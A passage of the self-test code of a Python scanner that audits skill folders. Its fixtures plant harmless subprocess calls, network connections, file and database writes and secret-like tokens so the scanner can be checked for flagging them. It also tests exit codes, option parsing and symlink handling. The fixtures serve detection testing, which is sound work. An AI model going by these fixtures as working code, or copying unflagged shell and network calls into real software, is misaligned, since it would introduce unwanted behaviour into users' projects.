         {"PY01", "PY02", "PY03"}, {"PY02", "PY06"},
         {("FAIL", "PY03", 6), ("FAIL", "PY02", 6), ("FAIL", "PY03", 7), ("FAIL", "PY02", 7), ("FAIL", "PY03", 8),
          ("FAIL", "PY03", 9), ("FAIL", "PY03", 11), ("FAIL", "PY01", 12), ("WARN", "PY02", 13), ("WARN", "PY06", 1)},
         {10}),
        ("CRIT-07 asyncio subprocess and network calls, and a star import", {
            "scripts/aio.py": "import asyncio\nfrom asyncio import subprocess as aio_sub\nfrom os import *\n\n"
                              "async def main():\n    await asyncio.create_subprocess_exec('true')\n"
                              "    await asyncio.open_connection('example.com', 80)\n    loop = asyncio.get_running_loop()\n"
                              "    await loop.subprocess_shell(lambda: None, 'true')\n    system('true')\n    return aio_sub\n"},
         {"PY01", "PY03"}, {"PY06"},
         {("FAIL", "PY01", 2), ("FAIL", "PY03", 6), ("FAIL", "PY01", 7), ("FAIL", "PY03", 9), ("FAIL", "PY03", 10)}, {8}),
        ("CRIT-08 sqlite3, zipfile, tarfile, shelve and dbm writes", {
            "scripts/stores.py": "import dbm\nimport shelve\nimport sqlite3\nimport tarfile\nimport zipfile\n\n"
                                 "def main(p, a, dest):\n    sqlite3.connect(p).execute('create table t(x)')\n"
                                 "    zipfile.ZipFile(a).extractall(dest)\n    tarfile.open(a).extract('m', dest)\n"
                                 "    s = shelve.open(p)\n    s['k'] = 1\n    dbm.open(p, 'c')\n    tarfile.open(a, 'w:gz')\n"
                                 "    sqlite3.connect(':memory:')\n    dbm.open(p)\n"
                                 "    sqlite3.connect(f'file:{p}?mode=ro', uri=True)\n"},
         {"PY05"}, set(), {("FAIL", "PY05", k) for k in (8, 9, 10, 11, 13, 14)}, {15, 16, 17}),
        ("CRIT-08 logging file handlers, their subclasses and basicConfig(filename=)", {
            "scripts/logs.py": "import logging\nimport logging.handlers\n\nclass Mine(logging.FileHandler):\n    pass\n\n"
                               "def main(p):\n    logging.getLogger().addHandler(logging.FileHandler(p))\n"
                               "    logging.handlers.RotatingFileHandler(p)\n    logging.basicConfig(filename=p)\n    Mine(p)\n"
                               "    logging.getLogger().addHandler(logging.StreamHandler())\n"
                               "    logging.basicConfig(level=logging.INFO)\n"},
         {"PY05"}, set(), {("FAIL", "PY05", k) for k in (4, 8, 9, 10)}, {12, 13}),
        ("CRIT-08 os.write, metadata changes, an opener by alias or by reference, tempfile outside self-test", {
            "scripts/misc.py": "import functools\nimport os\nimport shutil\nimport tempfile\n\ndef main(p, q, z):\n"
                               "    fd = os.open(p, os.O_RDONLY)\n    os.write(fd, b'x')\n    shutil.copymode(p, q)\n"
                               "    os.mkfifo(q)\n    o = open\n    o(p, 'w')\n    functools.partial(open, mode='w')(p)\n"
                               "    tempfile.mkdtemp()\n    os.utime(p)\n    z.open('member', 'w')\n    z.copy_into(q)\n"
                               "    os.open(p, os.O_RDONLY | os.O_CREAT)\n    print(dict(a=1).copy(), q.replace('a', 'b'))\n"},
         {"PY05"}, {"PY05"},
         {("FAIL", "PY05", k) for k in (8, 9, 10, 12, 14, 15, 16, 17, 18)} | {("WARN", "PY05", 13)}, {7, 11, 19}),
        ("CRIT-08 the new writers stay allowlisted in self-test scope", {
            "scripts/st.py": "import shutil\nimport sqlite3\nimport tempfile\nimport zipfile\nfrom pathlib import Path\n\n"
                             "def self_test():\n    tmp = Path(tempfile.mkdtemp())\n    sqlite3.connect(str(tmp / 'db')).close()\n"
                             "    with zipfile.ZipFile(tmp / 'a.zip', 'w') as z:\n        z.writestr('m', 'x')\n"
                             "    zipfile.ZipFile(tmp / 'a.zip').extractall(tmp / 'out')\n    shutil.rmtree(tmp)\n"},
         set(), set(), set(), set(), 4),  # four operations, each counted once: connect, ZipFile 'w', extractall, rmtree
        # `flag and other` runs only when the flag is set (the 2026-12-10 _tools/index.py main() shape);
        # a negated flag in an `and` still runs on every normal run.
        ("an and with the self-test flag keeps its self-test in scope; a negated flag does not", {
            "scripts/andflag.py": "import shutil\nimport sys\nimport tempfile\nfrom pathlib import Path\n\ndef self_test():\n"
                                  "    tmp = Path(tempfile.mkdtemp())\n    (tmp / 'a').unlink(missing_ok=True)\n    shutil.rmtree(tmp)\n\n"
                                  "def main(argv):\n    args = [a for a in argv if not a.startswith('-')]\n"
                                  "    if argv == ['--self-test'] and not args:\n        return self_test()\n"
                                  "    if '--self-test' not in argv and not args:\n        Path('x').unlink()\n\nmain(sys.argv[1:])\n"},
         {"PY04"}, set(), {("FAIL", "PY04", 16)}, {8, 9}, 2),
        # H4 of gate-script-hardening: a folder in which nothing was scanned is not a clean result.
        # Each of these printed `0 FAIL` and exited 0 before A02.
        ("H4 an empty folder scans nothing", {}, {"A02"}, set()),
        ("H4 a folder that holds only skipped folders scans nothing", skipped_only, {"A02"}, set()),
    ]
    wrong, total = 0, 0

    def verdict(name, res, want_fail, want_warn, extra=True, must=(), must_not=()):
        nonlocal wrong, total
        got_fail = {cid for level, cid, _, _ in res if level == "FAIL"}
        got_warn = {cid for level, cid, _, _ in res if level == "WARN"}
        at = {(level, cid, int(m.group(1))) for level, cid, _, detail in res for m in [re.match(r"line ([0-9]+):", detail)] if m}
        missing = sorted(set(must) - at)
        extra_lines = sorted(n for _, _, n in at if n in set(must_not))
        ok = got_fail == want_fail and got_warn == want_warn and extra and not missing and not extra_lines
        wrong += not ok
        total += 1
        note = (f"; missing {missing}" if missing else "") + (f"; findings on control lines {extra_lines}" if extra_lines else "")
        print(f"{'PASS' if ok else 'FAIL'} self-test {name}: expected FAIL {sorted(want_fail)} WARN {sorted(want_warn)}, "
              f"got FAIL {sorted(got_fail)} WARN {sorted(got_warn)}{note}")

    tmp = Path(tempfile.mkdtemp(prefix="skill-audit-selftest-"))
    try:
        for k, (name, files, want_fail, want_warn, *more) in enumerate(cases):
            must, must_not, want_ops = list(more) + [(), (), None][len(more):]
            d = tmp / f"case{k:02d}"
            write_fixture(d, files)
            res, _, ops, *_ = audit([d])
            hidden = all(token not in detail and aws_doc_key not in detail for _, _, _, detail in res)
            if want_ops is not None and ops != want_ops:
                print(f"     self-test {name}: expected {want_ops} allowlisted operation(s), got {ops}")
                hidden = False
            verdict(name, res, want_fail, want_warn, hidden, must, must_not)
        # Unknown options exit 2; `--` ends the options, so a path may start with a hyphen.
        for argv, want in ((["--bogus", "x"], "error"), (["-q", "x"], "error"), (["--verbose", "x"], "run"),
                           (["--self-test"], "self-test"), ([], "usage"), (["--verbose"], "usage"), (["--help"], "help"),
                           (["--", "-odd-name"], "run")):
            got = parse_args(argv)
            ok = got[0] == want and (want != "run" or got[2] == [a for a in argv if a not in ("--verbose", "--")])
            wrong += not ok
            total += 1
            print(f"{'PASS' if ok else 'FAIL'} self-test options {argv}: expected {want}, got {got[0]} {got[2]}")
        # H4, end to end: what `run` returns is the exit code, and its summary line counts what was
        # scanned, what was found and not scanned, and what was skipped by name.
        runs = tmp / "runs"
        write_fixture(runs / "empty", {})
        write_fixture(runs / "skipped", skipped_only)
        write_fixture(runs / "mixed", {"SKILL.md": "# demo - fixture\n", "node_modules/pkg/run.sh": hidden_sh})
        write_fixture(runs / "blob", {"blob.bin": b"\x00\x01\x02binary"})
        for name, names, want_exit, want_a02, want_why, want_summary in (
                ("an empty folder", ["empty"], 1, ["empty"], "no file was scanned here: no file was found.",
                 "0 file(s) scanned under 1 path(s), 0 not scanned, 0 folder(s) skipped by name: 1 FAIL, 0 WARN; "),
                ("a folder that holds only skipped folders", ["skipped"], 1, ["skipped"],
                 "no file was scanned here: 3 folder(s) skipped by name (.git, _library, node_modules),",
                 "0 file(s) scanned under 1 path(s), 0 not scanned, 3 folder(s) skipped by name "
                 "(.git, _library, node_modules): 1 FAIL, 0 WARN; "),
                ("a scanned file beside a skipped folder", ["mixed"], 0, [], "",
                 "1 file(s) scanned under 1 path(s), 0 not scanned, 1 folder(s) skipped by name (node_modules): 0 FAIL, 0 WARN; "),
                ("a scanned folder and an empty one", ["mixed", "empty"], 1, ["empty"], "no file was scanned here: no file was found.",
                 "1 file(s) scanned under 2 path(s), 0 not scanned, 1 folder(s) skipped by name (node_modules): 1 FAIL, 0 WARN; "),
                ("a named file that cannot be scanned", ["blob/blob.bin"], 1, ["blob/blob.bin"],
                 "no file was scanned here: 1 file(s) found but not scanned (FS02).",
                 "0 file(s) scanned under 1 path(s), 1 not scanned, 0 folder(s) skipped by name: 1 FAIL, 1 WARN; ")):
            buf = io.StringIO()
            with contextlib.redirect_stdout(buf):
                got_exit = run([str(runs / n) for n in names])
            lines = buf.getvalue().splitlines()
            got_a02 = [n for n in names if any(ln.startswith(f"FAIL A02 {runs / n}: {want_why}") for ln in lines)]
            count_a02 = sum(ln.startswith("FAIL A02 ") for ln in lines)
            summary = next((ln for ln in lines if " file(s) scanned under " in ln), "(no summary line)")
            ok = got_exit == want_exit and got_a02 == want_a02 and count_a02 == len(want_a02) and summary.startswith(want_summary)
            wrong += not ok
            total += 1
            print(f"{'PASS' if ok else 'FAIL'} self-test run on {name}: expected exit {want_exit}, A02 on {want_a02} "
                  f"saying `{want_why}`, summary `{want_summary.strip()}`; got exit {got_exit}, A02 as expected on {got_a02} "
                  f"({count_a02} A02 line(s)), summary `{summary[:len(want_summary) + 20].strip()}`")
        # H1: a folder that cannot be listed is a FAIL A03 and is counted, never dropped without a word.
        # os.walk is swapped through WALK to stand for a folder without read permission.
        global WALK
        real_walk = WALK

        def locked_sub(top, onerror=None, **more):
            if onerror is not None:
                onerror(PermissionError(13, "Permission denied", str(Path(top) / "locked")))
            yield from real_walk(top, onerror=onerror, **more)

        def locked_root(top, onerror=None, **more):
            if onerror is not None:
                onerror(PermissionError(13, "Permission denied", str(top)))
            yield from ()

        write_fixture(runs / "listed", {"SKILL.md": "# demo - fixture\n"})
        for name, walk, want_a03, want_a02, want_summary in (
                # With one path named, a finding below it is shown relative to it, as for a file.
                ("a scanned folder with a subfolder that cannot be listed", locked_sub, "locked", False,
                 "1 file(s) scanned under 1 path(s), 0 not scanned, 0 folder(s) skipped by name, "
                 "1 folder(s) not listed: 1 FAIL, 0 WARN; "),
                ("a named folder that cannot be listed", locked_root, str(runs / "listed"), True,
                 "0 file(s) scanned under 1 path(s), 0 not scanned, 0 folder(s) skipped by name, "
                 "1 folder(s) not listed: 2 FAIL, 0 WARN; ")):
            buf = io.StringIO()
            try:
                WALK = walk
                with contextlib.redirect_stdout(buf):
                    got_exit = run([str(runs / "listed")])
            finally:
                WALK = real_walk
            lines = buf.getvalue().splitlines()
            a03 = [ln for ln in lines if ln.startswith("FAIL A03 ")]
            a02 = [ln for ln in lines if ln.startswith("FAIL A02 ")]
            summary = next((ln for ln in lines if " file(s) scanned under " in ln), "(no summary line)")
            ok = (got_exit == 1 + want_a02 and len(a03) == 1 and "could not be listed" in a03[0]
                  and a03[0].startswith(f"FAIL A03 {want_a03}: ")
                  and len(a02) == want_a02 and all("1 folder(s) could not be listed (A03)" in ln for ln in a02)
                  and summary.startswith(want_summary))
            wrong += not ok
            total += 1
            print(f"{'PASS' if ok else 'FAIL'} self-test run on {name}: expected exit {1 + want_a02}, one A03 on "
                  f"{want_a03}, summary `{want_summary.strip()}`; got exit {got_exit}, {a03 + a02}, summary `{summary}`")
        d = tmp / "onlylink"
        write_fixture(d, {})
        try:
            os.symlink(d, d / "loop")
            res, *_ = audit([d])
            got = {(level, cid) for level, cid, _, _ in res if level != "PASS"}
            why = [detail for level, cid, _, detail in res if cid == "A02"]
            ok = got == {("FAIL", "A02"), ("WARN", "FS01")} and why == [nothing_scanned(0, 1, [])] \
                and why[0].startswith("no file was scanned here: 1 symlink(s) not followed (FS01).")
            wrong += not ok
            print(f"{'PASS' if ok else 'FAIL'} self-test a folder that holds only a symlink scans nothing: got {sorted(got)} {why}")
        except (OSError, NotImplementedError):
            print("PASS self-test a folder that holds only a symlink: skipped, this platform cannot create one")
        total += 1
        d = tmp / "links"
        write_fixture(d, {"SKILL.md": "# demo - fixture\n"})
        try:
            os.symlink(tmp.parent, d / "outside")
            os.symlink(d / "SKILL.md", d / "inside.md")
            res, *_ = audit([d])
            got = {(level, cid) for level, cid, _, _ in res if level != "PASS"}
            ok = got == {("FAIL", "FS01"), ("WARN", "FS01")}
            wrong += not ok
            print(f"{'PASS' if ok else 'FAIL'} self-test symlinks are reported and not followed: got {sorted(got)}")
        except (OSError, NotImplementedError):
            print("PASS self-test symlinks: skipped, this platform cannot create one")
        total += 1
        res, *_ = audit([Path(__file__)])
        verdict("this script scans itself clean", res, set(), set())
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    print(f"self-test: {total} cases, {wrong} wrong")
    return wrong


OPTIONS = {"--self-test", "--verbose", "-h", "--help"}


def parse_args(args):
    """-> (action, verbose, paths, message). action: run, self-test, help, usage or error.
    An unknown option is an error (exit 2), never a path and never ignored. `--` ends the options."""
    paths, opts, only_paths = [], set(), False
    for a in args:
        if only_paths or a == "-" or not a.startswith("-"):
            paths.append(a)
        elif a == "--":
            only_paths = True
        elif a in OPTIONS:
            opts.add(a)
        else:
            return "error", False, [], f"unknown option `{a}`"
    if opts & {"--self-test", "-h", "--help"} and (paths or len(opts) > 1 or only_paths):
        # --self-test and -h run only alone (schema.md, section 4): `--self-test FILE` must not
        # pass in place of a real check (final review, 2026-12-11).
        return "usage", False, [], "--self-test, -h and --help take no other argument"
    if "--self-test" in opts:
        return "self-test", False, [], ""
    if opts & {"-h", "--help"}:
        return "help", False, [], ""
    if not paths:
        return "usage", False, [], "no path given"
    return "run", "--verbose" in opts, paths, ""


def main():
    action, verbose, paths, message = parse_args(sys.argv[1:])
    if action == "self-test":
        sys.exit(min(self_test(), 100))
    if action in ("help", "usage", "error"):
        if message:
            print(f"skill_audit.py: {message}", file=sys.stderr)
        print(__doc__)
        sys.exit(0 if action == "help" else 2)
    sys.exit(min(run(paths, verbose), 100))


if __name__ == "__main__":
    main()
